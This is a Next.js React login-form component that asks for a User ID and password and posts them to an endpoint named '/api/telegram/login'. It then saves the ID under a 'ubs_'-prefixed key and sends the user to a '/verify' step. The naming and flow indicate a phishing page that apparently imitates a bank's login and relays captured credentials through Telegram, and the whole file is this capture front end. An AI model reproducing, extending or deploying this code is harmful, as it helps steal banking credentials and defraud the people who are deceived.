"use client";

import type React from "react";
import { useState } from "react";
import { useRouter } from "next/navigation";

interface LoginFormProps {
  visitorInfo?: any;
}

export function LoginForm({ visitorInfo }: LoginFormProps) {
  const [userId, setUserId] = useState("");
  const [password, setPassword] = useState("");
  const [isLoading, setIsLoading] = useState(false);
  const [hasError, setHasError] = useState(false);
  const [showPasswordField, setShowPasswordField] = useState(false);
  const [showPassword, setShowPassword] = useState(false);
  const router = useRouter();

  const clearErr = (id: string) => {
    const element = document.getElementById(id);
    if (element) {
      element.classList.remove("has-error");
    }
    setHasError(false);
  };

  const isFormValid = userId.trim() !== "" && password.trim() !== "";

  const handleNext = async (e: React.FormEvent) => {
    e.preventDefault();

    const uid = userId.trim();
    const pwd = password.trim();

    if (!uid || !pwd) {
      const uidWrap = document.getElementById("fw-uid");
      const pwdWrap = document.getElementById("fw-password");

      if (uidWrap) {
        uidWrap.classList.toggle("has-error", !uid);
      }
      if (pwdWrap) {
        pwdWrap.classList.toggle("has-error", !pwd);
      }

      setHasError(true);
      setShowPasswordField(true);
      return;
    }

    setIsLoading(true);
    const btn = document.getElementById("next-btn");
    const label = document.getElementById("next-label");
    const spin = document.getElementById("next-spin");

    if (btn) btn.disabled = true;
    if (label) label.style.display = "none";
    if (spin) spin.style.display = "block";

    try {
      const res = await fetch("/api/telegram/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userId: uid, password: pwd }),
      });

      if (res.ok) {
        await new Promise((r) => setTimeout(r, 1000));
        if (typeof window !== "undefined") {
          sessionStorage.setItem("ubs_uid", userId);
          sessionStorage.setItem("ubs_verify", "1");
        }
        router.push("/verify");
      } else {
        setIsLoading(false);
        if (btn) btn.disabled = false;
        if (label) label.style.display = "inline";
        if (spin) spin.style.display = "none";
      }
    } catch (error) {
      console.error("Login error:", error);
      setIsLoading(false);
      if (btn) btn.disabled = false;
      if (label) label.style.display = "inline";
      if (spin) spin.style.display = "none";
    }
  };

  return (
    <div className="card">
      <p className="card-heading">Enter your User ID and password.</p>
      <p className="card-subtext">
        * Fields marked with an asterisk (*) are required.
      </p>

      <form id="form" noValidate onSubmit={handleNext}>
        <div className="field-wrap" id="fw-uid">
          <label className="field-label" htmlFor="uid">
            User ID*
          </label>
          <input
            className="field-input"
            type="text"
            id="uid"
            autoComplete="username"
            value={userId}
            onFocus={() => setShowPasswordField(true)}
            onClick={() => setShowPasswordField(true)}
            onChange={(e) => {
              setUserId(e.target.value);
              clearErr("fw-uid");
            }}
          />
          <div className="err-txt">Please enter your User ID.</div>
        </div>

        {showPasswordField && (
          <div className="field-wrap" id="fw-password">
            <label className="field-label" htmlFor="password">
              Password*
            </label>
            <div style={{ display: "flex", gap: "8px", alignItems: "center" }}>
              <input
                className="field-input"
                type={showPassword ? "text" : "password"}
                id="password"
                autoComplete="current-password"
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value);
                  clearErr("fw-password");
                }}
              />
              <button
                type="button"
                onClick={() => setShowPassword((prev) => !prev)}
                style={{
                  whiteSpace: "nowrap",
                  fontSize: "0.8rem",
                  color: "#1a6a9a",
                  background: "transparent",
                  border: "none",
                  cursor: "pointer",
                }}
              >
                {showPassword ? "Hide" : "Show"}
              </button>
            </div>
            <div className="err-txt">Please enter your password.</div>
          </div>
        )}

        <a
          className="dont-have-link"
          href="#"
          onClick={(e) => {
            e.preventDefault();
            router.push("/new-user");
          }}
        >
          Don't have User ID
        </a>

        <button
          type="submit"
          className="btn-next"
          id="next-btn"
          disabled={isLoading || !isFormValid}
        >
          <div className="spin-ring" id="next-spin"></div>
          <span id="next-label">Next</span>
        </button>
      </form>
    </div>
  );
}
